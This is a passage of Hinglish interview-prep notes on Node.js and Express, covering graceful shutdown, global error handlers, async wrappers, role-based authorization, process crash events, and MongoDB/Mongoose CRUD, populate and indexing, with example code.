app.get('/health', (req, res) => res.status(isShuttingDown ? 503 : 200).send(isShuttingDown ? 'shutting down' : 'ok'));

app.get('/slow', async (req, res) => {
  await new Promise((r) => setTimeout(r, 5000));   // 5 sec ki request
  res.send('done ✅');
});

const server = app.listen(3000, () => console.log('Server on 3000'));

async function shutdown(signal) {
  if (isShuttingDown) return;          // do baar signal aaye to bhi ek hi baar chale
  isShuttingDown = true;
  console.log(`${signal} received, shutting down gracefully...`);

  // ⏱️ Safety net: 10 sec mein band nahi hua to zabardasti
  const forceExit = setTimeout(() => {
    console.error('Forcing shutdown after timeout');
    process.exit(1);
  }, 10_000);
  forceExit.unref();                   // yeh timer khud process ko zinda na rakhe

  try {
    // 1️⃣ Nayi connections band, chalti requests poori hone do
    await new Promise((resolve, reject) => server.close((err) => (err ? reject(err) : resolve())));
    console.log('HTTP server closed');

    // 2️⃣ Baaki resources band
    await mongoose.connection.close();
    // await redis.quit();
    // await queue.close();
    console.log('DB connections closed');

    // 3️⃣ Saaf exit
    process.exit(0);
  } catch (err) {
    console.error('Error during shutdown', err);
    process.exit(1);
  }
}

process.on('SIGTERM', () => shutdown('SIGTERM'));   // Docker / Kubernetes / PM2
process.on('SIGINT', () => shutdown('SIGINT'));     // Ctrl+C

// Bugs: log karo, phir graceful shutdown (state pe bharosa nahi)
process.on('uncaughtException', (err) => { console.error(err); shutdown('uncaughtException'); });
process.on('unhandledRejection', (reason) => { console.error(reason); shutdown('unhandledRejection'); });




⚠️ Important details
a) server.close() keep-alive connections ka wait karta hai

Browsers connection khula rakhte hain (keep-alive). server.close() naye connections band karta hai, lekin idle keep-alive connections ki wajah se callback der se aa sakta hai. Node 18.2+ mein:

server.close(cb);
server.closeIdleConnections();   // idle connections turant band
// server.closeAllConnections(); // last resort: sab band (chalti requests bhi)


"Graceful shutdown means stopping a Node server without dropping work in progress. When the process receives SIGTERM, which Docker, Kubernetes and PM2 send on deploys, or SIGINT on Ctrl+C, I mark the app as shutting down so health checks return 503 and the load balancer stops routing traffic, then call server.close() so no new connections are accepted while in-flight requests finish, closing idle keep-alive connections as well. After that I close the database, Redis and queue connections, flush logs and exit with code 0. Because the orchestrator sends SIGKILL after a grace period, I add a timeout that force-exits if cleanup hangs, using unref so it doesn't keep the process alive, and I guard against the handler running twice. The same shutdown path runs after uncaught exceptions, since the process state can't be trusted. This prevents half-finished transactions and failed requests and is what makes zero-downtime deploys possible."
```


# Global error handler?
A global error handler is a centralized Express error-handling middleware that catches errors from across the application, processes them consistently, and sends an appropriate response to the client.

"A global error handler is a single Express error-handling middleware with four parameters, registered after all routes and the 404 handler, so every error passed to next(err) or thrown in a route ends up there. Routes and services just throw custom errors like AppError with a status code, and the handler builds a consistent JSON response, logs server-side failures, shows the message only for operational errors and a generic 500 for bugs, never exposes stack traces in production, and defers to Express's default handler if headers were already sent. In Express 4 async errors have to be forwarded with a wrapper or try/catch. Since it only covers the request cycle, process-level handlers for uncaught exceptions and unhandled rejections complete the picture."

```js

a global error handler is one error-handling middleware, registered after all routes, that catches every error passed to next(err) anywhere in the app and turns it into one consistent HTTP response.


Why have one

Without it, every route builds its own error response:

// ❌ Repeated in every route, with a different format each time
app.get('/users/:id', async (req, res) => {
  try { ... }
  catch (err) { res.status(500).send('Error!'); }
});
app.get('/orders/:id', async (req, res) => {
  try { ... }
  catch (e) { res.json({ success: false, msg: e.message, stack: e.stack }); }   // leaks the stack 😬
});

With it, routes just throw, and one place decides the status, the format, logging and what to hide.


// errors/AppError.js
class AppError extends Error {
  constructor(message, statusCode = 500, code = 'INTERNAL_ERROR') {
    super(message);
    this.statusCode = statusCode;
    this.code = code;
    this.isOperational = true;
  }
}
module.exports = AppError;


// middleware/globalErrorHandler.js
module.exports = function globalErrorHandler(err, req, res, next) {   // 4 params
  if (res.headersSent) return next(err);   // too late to send a new response

  const statusCode = err.statusCode || 500;
  if (statusCode >= 500) console.error(err);   // log bugs and server failures

  res.status(statusCode).json({
    error: {
      code: err.code || 'INTERNAL_ERROR',
      message: err.isOperational ? err.message : 'Something went wrong',
      ...(process.env.NODE_ENV !== 'production' && { stack: err.stack }),
    },
  });
};


// app.js
app.use(express.json());
app.use('/api/users', usersRouter);
app.use('/api/orders', ordersRouter);

app.use((req, res, next) => next(new AppError('Route not found', 404, 'NOT_FOUND')));   // 404
app.use(globalErrorHandler);                                                           // LAST








const express = require("express");

const app = express();

app.get("/users", (req, res, next) => {
  try {
    //  const users = await User.find();
    throw new Error("Database failed");
  } catch (error) {
    next(error);
  }
});

// Global Error Handler
app.use((err, req, res, next) => {
  console.error(err);

  res.status(500).json({
    success: false,
    message: "Something went wrong"
  });
});

app.listen(3000);
```


#  AppError class
Custom operational errors
```js
// utils/AppError.js

class AppError extends Error {
  constructor(message, statusCode) {
    super(message);

    this.statusCode = statusCode;
    this.status = `${statusCode}`.startsWith("4")
      ? "fail"
      : "error";

    this.isOperational = true;

    Error.captureStackTrace(this, this.constructor);
  }
}

module.exports = AppError;

// use it later
throw new AppError("User not found", 404);
// or  404 Handler
const AppError = require("./utils/AppError");

app.use((req, res, next) => {
  next(
    new AppError(
      `Route ${req.originalUrl} not found`,
      404
    )
  );
});
```
```js
const errorMiddleware = (
  err,
  req,
  res,
  next
) => {

  console.error(err);

  if (err.isOperational) {
    return res.status(err.statusCode).json({
      success: false,
      message: err.message
    });
  }

  return res.status(500).json({
    success: false,
    message: "Internal Server Error"
  });
};

module.exports = errorMiddleware;
```

```js
const express = require("express");

const AppError = require("./utils/AppError");
const errorMiddleware = require("./middleware/errorMiddleware");

const userRoutes = require("./routes/userRoutes");

const app = express();

app.use(express.json());


// Routes
app.use("/api/users", userRoutes);


// 404 Handler
app.use((req, res, next) => {

  next(
    new AppError(
      `Route ${req.originalUrl} not found`,
      404
    )
  );

});

// Global Error Handler
app.use(errorMiddleware);

app.listen(3000, () => {
  console.log("Server running on port 3000");
});
```


A production-style global error handling system in Express typically uses a custom error class for operational errors, forwards errors with next(error), handles unknown errors centrally, and returns consistent responses without exposing sensitive implementation details.



# asyncHandler.js
instead of writing again and again 
```js
try {
   ...
} catch(error) {
   next(error);
}
```
```js
const asyncHandler = (fn) => {
  return (req, res, next) => {
    Promise
      .resolve(fn(req, res, next))
      .catch(next);
  };
};

module.exports = asyncHandler;

// use like this 👇
// controller
const getUsers = asyncHandler(async (req, res) => {

  const users = await User.find();

  res.json({
    success: true,
    users
  });

});

// Promise rejection
//       ↓
// .catch(next)
//       ↓
// Global Error Handler


Express 4 mein async wrapper kaise kaam karta hai?

Ek line mein: async wrapper ek chhota function hai jo aapke async route ko lapet deta hai. Agar route ka promise reject ho, to wrapper .catch(next) se error ko next(err) tak pahuncha deta hai, taaki global error handler use pakad sake.

const asyncHandler = (fn) => (req, res, next) =>
  Promise.resolve(fn(req, res, next)).catch(next);
1. Problem: Express 4 async errors nahi pakadta 😬

Express 4 andar se route ko kuch aise chalata hai:

try {
  handler(req, res, next);   // sirf SYNC throw pakda jaata hai
} catch (err) {
  next(err);
}

Ab async function dekho:

app.get('/users/:id', async (req, res) => {
  const user = await User.findById('bad-id');   // 💥 reject hua
  res.json(user);
});
async function kabhi throw nahi karta. Woh turant ek Promise return karta hai.
Error baad mein aata hai, jab promise reject hota hai. Tab tak Express ka try/catch khatam ho chuka hota hai.
Express 4 us returned promise ko dekhta hi nahi.

Result:

⚠️ UnhandledPromiseRejection (Node 15+ mein process crash ho sakta hai)
⏳ Client ki request latki rehti hai (koi response nahi) → timeout
❌ Global error handler tak error kabhi nahi pahunchta
2. Wrapper ko step by step samjho 🔍
const asyncHandler = (fn) => (req, res, next) =>
  Promise.resolve(fn(req, res, next)).catch(next);

Bina arrow shortcut ke:

function asyncHandler(fn) {                  // ① aapka async route function liya
  return function (req, res, next) {         // ② Express ko ek NAYA normal function diya
    const result = fn(req, res, next);       // ③ aapka route chalaya → Promise mila
    return Promise.resolve(result)           // ④ sync function ho to bhi Promise bana do
      .catch((err) => next(err));            // ⑤ reject hua → next(err) ✅
  };
}
Step	Kya hota hai
①	asyncHandler(myRoute) ek factory hai (factory function topic!)
②	Express ko ek normal (req, res, next) middleware milta hai
③	Request aane pe aapka async function chalta hai aur Promise deta hai
④	Promise.resolve isliye, taaki handler sync ho (koi Promise return na kare) to bhi .catch laga sake
⑤	Promise reject → .catch(next) → next(err) → global error handler 🎯

.catch(next) is the same as .catch((err) => next(err)). next khud ek function hai jo error leta hai, isliye seedha pass kar diya.

3. Use kaise karein
const asyncHandler = require('./utils/asyncHandler');

router.get('/:id', asyncHandler(async (req, res) => {
  const user = await User.findById(req.params.id);            // reject → error handler ✅
  if (!user) throw new AppError('User not found', 404);       // async mein throw = reject → error handler ✅
  res.json(user);
}));

// Controllers ke saath
router.post('/', asyncHandler(userController.createUser));

Flow:

GET /users/bad-id
  → wrapper chala → async route → await reject 💥
  → Promise rejected → .catch(next) → next(err)
  → global error handler → 500/404 JSON ✅ (request latki nahi)
4. Bina wrapper: har jagah try/catch 😩
router.get('/:id', async (req, res, next) => {
  try {
    const user = await User.findById(req.params.id);
    res.json(user);
  } catch (err) {
    next(err);
  }
});

Kaam karta hai, lekin har route mein yahi boilerplate. Ek jagah bhool gaye, to wahi route latak jaayega. Wrapper yeh repetition hata deta hai.

5. Doosre options
Option	Kaise
Apna asyncHandler	Upar wala 2-line function
express-async-handler package	Same cheez, npm se
express-async-errors	require('express-async-errors') ek baar app ke top pe. Express ko patch karta hai, wrapper ki zarurat nahi
Express 5 pe upgrade ⭐	Built-in: rejected promise khud next(err) banta hai. Wrapper hata do
6. ⚠️ Wrapper bhi yeh nahi pakadta
router.get('/x', asyncHandler(async (req, res) => {
  setTimeout(() => {
    throw new Error('Boom');   // ❌ alag call stack, promise ka hissa nahi → crash
  }, 100);

  fs.readFile('a.txt', (err, data) => {
    if (err) throw err;        // ❌ callback ke andar throw → bhi nahi pakda jaayega
  });
}));

Wrapper sirf usi promise ka reject pakadta hai jo route ne return kiya. Callbacks / timers ke errors ke liye ya to promise version use karo (fs.promises.readFile, await), ya manually next(err) call karo. (Yeh Express 5 mein bhi sach hai.)

🗣️ Interview mein aise bolo

"In Express 4 the router wraps handlers in a synchronous try/catch and ignores the returned value, but an async function never throws synchronously; it returns a promise that rejects later. So a rejected promise isn't caught, the request hangs, and Node reports an unhandled rejection. An async wrapper is a higher-order function, fn => (req, res, next) => Promise.resolve(fn(req, res, next)).catch(next). It returns a normal middleware that runs the handler, wraps the result in Promise.resolve so it also works for sync handlers, and forwards any rejection to next, so it reaches the global error handler. It removes repetitive try/catch blocks. Alternatives are the express-async-errors package or upgrading to Express 5, which does this natively. It still won't catch errors thrown inside timers or callbacks, because they aren't part of the returned promise."
```




#  Role-based authorization?
Role-Based Authorization (RBAC) is an access-control mechanism where permissions are assigned to roles, and users gain access to resources based on their assigned roles.
```js
// user jwt payload 
{
  userId: 101,
  role: "admin"
}
const authorize = (...allowedRoles) => {
  return (req, res, next) => {

    if (!allowedRoles.includes(req.user.role)) {
      return res.status(403).json({
        message: "Access denied"
      });
    }

    next();
  };
};

// use 
app.delete(
  "/users/:id",
  authMiddleware,
  authorize("admin"),
  deleteUser
);

```
# 🔐 Permission-Based Authorization
Permission-based authorization is an access-control mechanism where access is granted based on specific permissions assigned to a user or role, rather than only checking the user's role.

```js
// A user might have:

{
  name: "Priti",
  permissions: [
    "user:read",
    "user:update"
  ]
}

// middleware
const authorizePermission = (permission) => {
  return (req, res, next) => {
    if (!req.user.permissions.includes(permission)) {
      return res.status(403).json({
        message: "Permission denied"
      });
    }

    next();
  };
};

// use:
app.delete(
  "/users/:id",
  authMiddleware,
  authorizePermission("user:delete"),
  deleteUser
);
```

**Permissions based**
                      User
                      ↓
                      Permissions
                      ├── user:read     ✅
                      ├── user:update   ✅
                      └── user:delete   ❌

**Role-Based**
 Admin
 ↓
Can delete users


# Unhandled Promise rejection ?
An unhandled Promise rejection is a rejected Promise for which no rejection handler has been attached, such as .catch() or an appropriate try...catch around await.
```js
app.get("/users", async (req, res) => {
  const users = await User.find();

  res.json(users);
});
```
In **Express 4**, if User.find() rejects here, nobody catches it → unhandled Promise rejection (request hangs; in Node 15+ the process crashes by default). **Express 5** automatically forwards rejected promises from async handlers to next(err).

Better:
Handle by async/await + try...catch
```js
app.get("/users", async (req, res, next) => {
  try {
    const users = await User.find();

    res.json(users);
  } catch (error) {
    next(error);
  }
});

// Then  
app.use((err, req, res, next) => {
  res.status(500).json({
    message: "Something went wrong"
  });
});
```

# uncaughtException vs unhandledRejection ?
uncaughtException is an event emitted by Node.js when an exception is thrown and remains uncaught within the event loop, potentially causing the Node.js process to terminate.

uncaughtException handles uncaught synchronous exceptions, while unhandledRejection refers to rejected Promises that have no rejection handler.


```js
uncaughtException: ek synchronous throw jise kisi try/catch ne nahi pakda, aur woh call stack ke upar tak pahunch gaya.
unhandledRejection: ek Promise reject hua aur uspe koi .catch() ya try/catch + await nahi tha.

Kab aate hain? 🔍
uncaughtException
process.on('uncaughtException', (err, origin) => {
  console.error('Uncaught:', err.message, '| origin:', origin);
});

setTimeout(() => {
  null.name;        // 💥 TypeError, koi try/catch nahi
}, 100);

// Callback ke andar throw
fs.readFile('missing.txt', (err) => {
  if (err) throw err;   // 💥 uncaughtException
});

// EventEmitter 'error' bina listener ke
const emitter = new EventEmitter();
emitter.emit('error', new Error('boom'));   // 💥 uncaughtException





unhandledRejection
process.on('unhandledRejection', (reason, promise) => {
  console.error('Unhandled rejection:', reason);
});

Promise.reject(new Error('DB down'));                // 💥 koi .catch nahi

async function loadUser() {
  throw new Error('User not found');                 // async mein throw = reject
}
loadUser();                                          // 💥 await / .catch nahi lagaya

fetch('https://bad.url');                            // 💥 rejected, aur kisi ne handle nahi kiya


"Both are process-level events and the last line of defence. uncaughtException fires when a synchronous throw reaches the top of the call stack without a try/catch, for example inside a timer, a callback, or an error event with no listener. unhandledRejection fires when a promise rejects and no .catch or awaited try/catch handles it, typically from a missing await. Its listener receives the reason and the promise, and since Node 15 an unhandled rejection crashes the process by default, like an uncaught exception, instead of just warning. Neither should be used to keep the app running, because its state may be corrupted. I log the error with context, run a graceful shutdown with a timeout, and exit with a non-zero code so PM2, Docker or Kubernetes restarts the process. Often I rethrow unhandled rejections so both go through the same path. The real fix is in the code: awaiting and catching promises, using Express 5 or an async wrapper, passing callback errors along, and adding error listeners to emitters."
```
```js
process.on("uncaughtException", (err) => {
  console.error("Uncaught Exception:", err);
  process.exit(1); // app state may be corrupted → log, exit, let PM2/Docker restart
});

process.on("unhandledRejection", (reason) => {
  console.error("Unhandled Rejection:", reason);
  server.close(() => process.exit(1)); // graceful exit
});

setTimeout(() => { throw new Error("boom"); });   // → uncaughtException
Promise.reject(new Error("db failed"));          // → unhandledRejection
```
These are a last-resort safety net for logging and shutting down — not a replacement for proper try/catch.


# What should you do when Process crashes?
When a Node.js process crashes, we should log the root cause, gracefully shut down the process and release resources, then use a process manager or container orchestrator to automatically restart it. Unexpected errors such as uncaughtException and unhandledRejection should not be silently ignored.
1. Error  log 
2. Graceful shutdown  (Server ko suddenly kill karne ke bajay existing connections/cleanup complete karne do:)
3. Use Process Manager (PM2)  (pm2 start server.js)
                          Node.js Process
                                ↓
                              Crash ❌
                                ↓
                              PM2 detects
                                ↓
                            Restart 🔄
                                ↓
                          Node.js Process
4. Health monitoring
```js
// GET/health
app.get("/health", (req, res) => {
  res.json({
    status: "ok"
  });
});
```

# What is Graceful shutdown ?

Graceful shutdown is the process of safely stopping a Node.js application by finishing or allowing existing requests to complete and closing resources such as database connections, servers, and Redis connections before the process exits.

```js
const express = require("express");

const app = express();

const server = app.listen(3000, () => {
  console.log("Server running");
});

// Server ko suddenly kill karne ke bajay existing connections/cleanup complete karne do:
const shutdown = () => {
  console.log("Shutting down...");

  server.close(() => {
    console.log("Server closed");

    // DB connection close
    // Redis connection close
    // Other cleanup

    process.exit(0);
  });
};

process.on("SIGTERM", shutdown);
process.on("SIGINT", shutdown);
```

# SIGTERM vs SIGINT
SIGTERM (Signal Terminate) is a signal sent to a process requesting it to terminate gracefully, allowing the application to perform cleanup before exiting.

Common use: Docker, Kubernetes, PM2, or process managers.

SIGINT (Signal Interrupt) is a signal sent to a process to interrupt its execution, commonly generated when the user presses Ctrl + C in the terminal.

Common use: Manually stopping a Node.js application during development.
```js
// code.js
  process.on("SIGTERM", () => {
  console.log("SIGTERM received");
  // graceful shutdown
});

process.on("SIGINT", () => {
  console.log("SIGINT received");
  // graceful shutdown
});
```


## Database & Node.js

# How Node.js communicates with MongoDB?
Node.js communicates with MongoDB through the MongoDB Node.js Driver or an ODM such as Mongoose, which manages the connection and sends database operations over the MongoDB protocol.

In Node.js, MongoDB communication is handled through the official MongoDB Node.js Driver, which provides MongoClient to establish a connection and methods to perform CRUD operations on MongoDB databases and collections.

```js
// MongoDB Driver install
// 1. Import MongoDB Driver

const { MongoClient } = require("mongodb");
// 2. MongoDB Connection URI

// Local MongoDB server
// 27017 = MongoDB  default port

const uri = "mongodb://127.0.0.1:27017";

// 3. Create MongoDB Client

const client = new MongoClient(uri);

// 4. Connect to MongoDB
async function connectDB() {

  try {
    // Connect Node.js → MongoDB
    await client.connect();

    console.log("MongoDB connected successfully");

    // 5. Select Database
    const db = client.db("myapp");

    // 6. Select Collection
    const users = db.collection("users");

    // 7. CREATE / INSERT
    const insertResult = await users.insertOne({
      name: "Priti",
      age: 25,
    });

    console.log("Inserted:", insertResult);

    // 8. READ / FIND
    const data = await users
      .find()
      .toArray();

    console.log("Users:", data);

    // 9. UPDATE
    const updateResult = await users.updateOne(
      {
        name: "Priti",
      },
      {
        $set: {
          age: 26,
        },
      }
    );
    console.log("Updated:", updateResult);

    // 10. DELETE
    const deleteResult = await users.deleteOne({
      name: "Priti",
    });
    console.log("Deleted:", deleteResult);
  } catch (error) {
    // 11. Error Handling
    console.error("MongoDB Error:", error);

  } finally {
    // 12. Close Connection
    await client.close();
    console.log("MongoDB connection closed");
  }
}
connectDB();
```

# CRUD in Node.js
```js
// IMPORT MODULES
const http = require("http");
const { MongoClient, ObjectId } = require("mongodb");

// MONGODB CONFIGURATION
const uri = "mongodb://127.0.0.1:27017";

const client = new MongoClient(uri);

// SERVER CONFIGURATION

const PORT = 3000;
// DATABASE CONNECTION

let todosCollection;

// HELPER: SEND JSON RESPONSE

function sendResponse(res, statusCode, data) {
  res.writeHead(statusCode, {
    "Content-Type": "application/json",
  });
  res.end(JSON.stringify(data));
}

// HELPER: READ REQUEST BODY

function getRequestBody(req) {
  return new Promise((resolve, reject) => {
    let body = "";

    // Request body chunks mein aa sakti hai
    req.on("data", (chunk) => {
      body += chunk.toString();
    });

    // Jab complete body aa jaye
    req.on("end", () => {
      try {
        const data = body ? JSON.parse(body) : {};
        resolve(data);
      } catch (error) {
        reject(error);
      }
    });
    req.on("error", (error) => {
      reject(error);
    });
  });
}

// CREATE TODO
// POST /todos

async function createTodo(req, res) {
  try {
    const body = await getRequestBody(req);
    const { title } = body;

    // Validation
    if (!title) {
      return sendResponse(res, 400, {
        message: "Title is required",
      });
    }

    // Todo object
    const todo = {
      title,
      completed: false,
      createdAt: new Date(),
    };

    // MongoDB mein insert
    const result = await todosCollection.insertOne(todo);
    sendResponse(res, 201, {
      message: "Todo created",
      todo: {
        _id: result.insertedId,
        ...todo,
      },
    });

  } catch (error) {
    console.error(error);
    sendResponse(res, 500, {
      message: "Failed to create todo",
    });
  }
}

// GET ALL TODOS
// GET /todos

async function getTodos(req, res) {
  try {
    const todos = await todosCollection
      .find()
      .toArray();
    sendResponse(res, 200, {
      todos,
    });
  } catch (error) {
    console.error(error);
    sendResponse(res, 500, {
      message: "Failed to fetch todos",
    });
  }
}

// GET SINGLE TODO
// GET /todos/:id

async function getTodo(req, res, id) {
  try {
    // String ID ko MongoDB ObjectId mein convert
    const todoId = new ObjectId(id);
    const todo = await todosCollection.findOne({
      _id: todoId,
    });

    if (!todo) {
      return sendResponse(res, 404, {
        message: "Todo not found",
      });
    }
    sendResponse(res, 200, {
      todo,
    });
  } catch (error) {
    console.error(error);
    sendResponse(res, 400, {
      message: "Invalid todo ID",
    });
  }
}

// UPDATE TODO
// PATCH /todos/:id

async function updateTodo(req, res, id) {
  try {
    const body = await getRequestBody(req);
    const todoId = new ObjectId(id);
    const updateData = {};

    // Agar title diya gaya hai
    if (body.title !== undefined) {
      updateData.title = body.title;
    }

    // Agar completed diya gaya hai
    if (body.completed !== undefined) {
      updateData.completed = body.completed;
    }

    // MongoDB update
    const result = await todosCollection.updateOne(
      {
        _id: todoId,
      },
      {
        $set: updateData,
      }
    );
    if (result.matchedCount === 0) {
      return sendResponse(res, 404, {
        message: "Todo not found",
      });
    }
    sendResponse(res, 200, {
      message: "Todo updated",
    });
  } catch (error) {
    console.error(error);
    sendResponse(res, 400, {
      message: "Invalid todo ID",
    });
  }
}

// DELETE TODO
// DELETE /todos/:id

async function deleteTodo(req, res, id) {
  try {
    const todoId = new ObjectId(id);
    const result = await todosCollection.deleteOne({
      _id: todoId,
    });
    if (result.deletedCount === 0) {
      return sendResponse(res, 404, {
        message: "Todo not found",
      });
    }
    sendResponse(res, 200, {
      message: "Todo deleted",
    });

  } catch (error) {
    console.error(error);
    sendResponse(res, 400, {
      message: "Invalid todo ID",
    });
  }
}

// HTTP SERVER
const server = http.createServer(async (req, res) => {
  const method = req.method;
  // Example:
  // /todos
  // /todos/65abc123...

  const url = new URL(
    req.url,
    `http://${req.headers.host}`
  );
  const pathname = url.pathname;
  console.log(method, pathname);

  // POST /todos
  if (
    method === "POST" &&
    pathname === "/todos"
  ) {
    return createTodo(req, res);
  }

  // GET /todos
  if (
    method === "GET" &&
    pathname === "/todos"
  ) {
    return getTodos(req, res);
  }

  // /todos/:id
  if (pathname.startsWith("/todos/")) {
    const id = pathname.split("/")[2];

    // GET /todos/:id
    if (method === "GET") {
      return getTodo(req, res, id);
    }

    // PATCH /todos/:id
    if (method === "PATCH") {
      return updateTodo(req, res, id);
    }

    // DELETE /todos/:id
    if (method === "DELETE") {
      return deleteTodo(req, res, id);
    }
  }

  // ROUTE NOT FOUND
  sendResponse(res, 404, {
    message: "Route not found",
  });
});

// START DATABASE + SERVER
async function startServer() {
  try {
    // MongoDB connection
    await client.connect();
    console.log("MongoDB connected");

    // Database select
    const db = client.db("todoApp");

    // Collection select
    todosCollection = db.collection("todos");

    // Start HTTP server
    server.listen(PORT, () => {
      console.log(
        `Server running at http://localhost:${PORT}`
      );
    });
  } catch (error) {
    console.error(
      "Failed to start server:",
      error
    );
    process.exit(1);
  }
}
startServer();
```

# What is Mongoose kya hai?
Mongoose is an ODM (Object Data Modeling) library for Node.js and MongoDB that provides schemas, models, validation, and convenient methods for interacting with MongoDB.
```js
const mongoose = require("mongoose");

// Schema
const userSchema = new mongoose.Schema({
  name: {
    type: String,
    required: true
  },

  age: {
    type: Number
  }
});

// Model
const User = mongoose.model("User", userSchema);

// Create user
const user = await User.create({
  name: "Priti",
  age: 25
});
```

# What is Mongoose schema ?
A Mongoose Schema is a blueprint that defines the structure, types, validation rules, and other behavior of documents managed by a Mongoose model.
```js
const mongoose = require("mongoose");

const userSchema = new mongoose.Schema({
  name: {
    type: String,
    required: true
  },

  email: {
    type: String,
    required: true,
    unique: true
  },

  age: {
    type: Number,
    min: 18
  }
});
```

# What is Model?
A Mongoose Model is a JavaScript object created from a Schema that provides an interface to interact with a MongoDB collection and perform database operations like create, read, update, and delete (querying documents).
```js
// Schema
const userSchema = new mongoose.Schema({
  name: String,
  age: Number
});

// Model
const User = mongoose.model("User", userSchema);

// Avoid "OverwriteModelError: Cannot overwrite `User` model once compiled" (e.g. hot reload in Next.js):
const User=  mongoose.models.User ||
  mongoose.model("User", userSchema);

// operations 
// 1. Create Methods
              Model.create()//mongoose
              Model.insertMany()//mongoose 
              // insertOne() → MongoDB native driver: db.collection("users").insertOne()
// 2. Read Methods
                  Model.find()
                  Model.findOne()
                  Model.findById()
                  Model.exists()
                  Model.countDocuments()
                  Model.distinct()
// 3. Update Methods
                  Model.updateOne()
                  Model.updateMany()
                  Model.findByIdAndUpdate()
                  Model.findOneAndUpdate()
// 4. Delete Methods
                  Model.deleteOne()
                  Model.deleteMany()
                  Model.findByIdAndDelete()
                  Model.findOneAndDelete()

// 5. Query / Advanced Methods/method chaining 
                  Model.bulkWrite()
                            find()
                            sort()
                            skip()
                            limit()
                            select()
                            populate()
                            lean()
```

# What is populate() in Mongoose?
populate() is a Mongoose method used to replace referenced MongoDB ObjectIds with the corresponding (actual data ) documents from another collection.

Populate chaining is used to populate multiple references in a query, while nested populate is used when a referenced document itself contains another reference that also needs to be populated.
```js
const postSchema = new mongoose.Schema({
  title: String,
  author: {
    type: mongoose.Schema.Types.ObjectId,// this store reference id of User 
    ref: "User"
  }
});
// Without populate
const post = await Post.findOne();
console.log(post);
{
  "title": "Learn Node.js",
  "author": "64abc123"// Without populate we gets ref id only ,Not actual Data
}

// With populate()
const post = await Post.findOne().populate("author")
console.log(post);// gets  exact data 

{
  "title": "Learn Node.js",
  "author": {                         // gets  exact data 
    "_id": "64abc123",
    "name": "Priti",
    "email": "priti@gmail.com"
  }
}

// Specific fields bhi le sakte ho
const post = await Post
  .findOne()
  .populate("author", "name email");// selects name & email — _id is STILL included by default (use "name email -_id" to remove it)

  {
  "title": "Learn Node.js",
  "author": {
    "_id": "64abc123",
    "name": "Priti",
    "email": "priti@gmail.com"
  }
}

// Suppose  have 
// 1. User Schema
const userSchema = new mongoose.Schema({
  name: String,
  email: String
});
// 2. Category Schema
const categorySchema = new mongoose.Schema({
  name: String
});
// 3. Comment Schema
const commentSchema = new mongoose.Schema({
  text: String,
  user: {
    type: mongoose.Schema.Types.ObjectId,
    ref: "User"
  }
});
// 4. Post Schema
const postSchema = new mongoose.Schema({
  title: String,

  content: String,

  author: {
    type: mongoose.Schema.Types.ObjectId,
    ref: "User"
  },

  category: {
    type: mongoose.Schema.Types.ObjectId,
    ref: "Category"
  },

  comments: [
    {
      type: mongoose.Schema.Types.ObjectId,
      ref: "Comment"
    }
  ]
});

// we gets data like this without populate
{
  "_id": "post101",
  "title": "Learn Node.js",
  "content": "Node.js is a runtime...",
  "author": "user101",
  "category": "cat101",
  "comments": [
    "comment101",
    "comment102"
  ]
}

// Multiple fields populate
// → Same document ke multiple references
const post = await Post
  .findById(postId)
  .populate("author")
  .populate("category")
  .populate("comments");

// Now getting 
{
  "title": "Learn Node.js",
  "author": {
    "name": "Priti"
  },
  "category": {
    "name": "Programming"
  },
  "comments": [
    {
      "_id": "comment101",
      "text": "Very useful!"
    },
    {
      "_id": "comment102",
      "text": "Nice explanation!"
    }
  ]
}

// Nested populate
// → Populated document ke andar ka reference
const post = await Post
  .findById(postId)
  .populate("author")
  .populate("category")
  .populate({
    path: "comments",
    populate: {
      path: "user"
    }
  });
//
  {
  "title": "Learn Node.js",
  "author": {
    "name": "Priti"
  },
  "category": {
    "name": "Programming"
  },
  "comments": [
    {
      "text": "Very useful!",
      "user": {
        "name": "Rahul",
        "email": "rahul@gmail.com"
      }
    },
    {
      "text": "Nice explanation!",
      "user": {
        "name": "Amit",
        "email": "amit@gmail.com"
      }
    }
  ]
}
```

# What is MongoDB indexing?
MongoDB indexing is a data-optimization technique that creates indexes on fields to speed up query operations by avoiding unnecessary full collection scans.

```js
db.users.find({
  email: "priti@gmail.com"
});// this scan whole document one by one 

//✅ With Index (mongodb)

db.users.createIndex({
  email: 1
});

// mongoose index 
const userSchema = new mongoose.Schema({
  name: String,
  email: {
    type: String,
    index: true// adding
  }
});
// or  use this 
userSchema.index({
  email: 1
});
              // 1  → Ascending
              // -1 → Descending


// Compound Index
// Multiple fields par ek index:
db.users.createIndex({
  age: 1,
  city: 1
});
//usefull query 
db.users.find({
  age: 25,
  city: "Delhi"
});

// Unique Index
db.users.createIndex(
  { email: 1 },
  { unique: true }
)
// Trade-off: indexes speed up reads but use extra storage and slow down writes (every insert/update must update the index).
```


# find() vs findOne()
find() returns an array containing all matching documents or [] if no document matches, whereas findOne() returns the first matching document or null if no document matches.

```js
Collection
│
├── Priti   age: 25  ← match
├── Vipin   age: 25  ← match
├── Amit    age: 25  ← match
└── Neha    age: 30

const users = await User.find();// return array of doc

[
  {name:"Priti",age:25},
  {name:"Vipin",age:25},
  {name:"Amit",age:25},
  {name:"Neha",age:30},
]


const users = await User.find({ age: 25 })// 
[
  {name:"Priti",age:25},
  {name:"Vipin",age:25},
  {name:"Amit",age:25},
]

//first matching document
const users= await User.findOne({age:25});// { name: "Priti", age: 25 }  (first match, an object — not an array)

// const user = await User.findOne({
//   email: "priti@gmail.com"
// });

```

# findById()
findById() returns the document matching the specified _id, or null if no matching document exists.
```js
User.findById(req.params.id)
// __id
const user = await User.findById("64abc123...");
```

# insertOne() vs insertMany()   in MongoDB?
insertOne() inserts a single document into a MongoDB collection and returns an InsertOneResult containing the ID of the inserted document.

```js
const result = await db.collection("users").insertOne({
  name: "Priti",
  age: 25
});
console.log(result);
// Returns 
{
  acknowledged: true,
  insertedId: ObjectId("...")
}
```

insertMany() inserts multiple documents into a MongoDB collection and returns an InsertManyResult containing the IDs of the inserted documents.
```js
const result = await db.collection("users").insertMany([
  {
    name: "Priti",
    age: 25
  },
  {
    name: "Rahul",
    age: 30
  }
]);

console.log(result);

// Returns 
{
  acknowledged: true,
  insertedIds: {
    0: ObjectId("..."),
    1: ObjectId("...")
  }
}
```



# What is Model.create() vs insertMany() in mongoose?
**Model.create()**
Creates one or more documents through a Mongoose model and returns the created document(s).
```js
const user = await User.create({
  name: "Priti",
  age: 25
});

console.log(user);

//   Returns: created Mongoose document
{
  _id: "...",
  name: "Priti",
  age: 25
}
```
**Model.insertMany()**
